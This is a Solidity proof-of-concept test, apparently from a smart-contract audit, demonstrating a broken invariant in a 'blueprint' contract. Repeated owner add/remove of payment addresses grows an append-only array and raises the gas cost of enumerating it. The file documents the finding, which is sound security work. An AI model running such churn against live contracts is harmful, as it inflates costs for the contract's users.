// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("broken_invariant", 1);

        uint256 beforeLen = blueprint.getPaymentAddresses().length;
        uint256 gasBefore = _gasGetPaymentAddresses();

        // Owner churn: add then remove distinct addresses. Removal only flips
        // paymentAddressEnableMp and never shrinks the append-only array.
        for (uint256 i = 0; i < 5; i++) {
            address p = address(uint160(0x1000 + i));
            blueprint.addPaymentAddress(p);
            blueprint.removePaymentAddress(p);
        }

        uint256 afterLen = blueprint.getPaymentAddresses().length;
        uint256 gasAfter = _gasGetPaymentAddresses();

        // Invariant broken: array length grows monotonically on add/remove churn.
        assertEq(afterLen, beforeLen + 5, "array did not grow monotonically on add/remove churn");

        // Enumeration cost grows monotonically with retained disabled entries.
        assertGt(gasAfter, gasBefore, "getPaymentAddresses gas did not grow");

        address[] memory list = blueprint.getPaymentAddresses();
        // The removed address is still retained in the enumeration array...
        assertEq(list[beforeLen], address(uint160(0x1000)), "removed address not retained");
        // ...even though it is disabled.
        assertFalse(
            blueprint.paymentAddressEnableMp(address(uint160(0x1000))),
            "removed address should be disabled"
        );
    }

    function _gasGetPaymentAddresses() private view returns (uint256 g) {
        uint256 start = gasleft();
        blueprint.getPaymentAddresses();
        g = start - gasleft();
    }
}

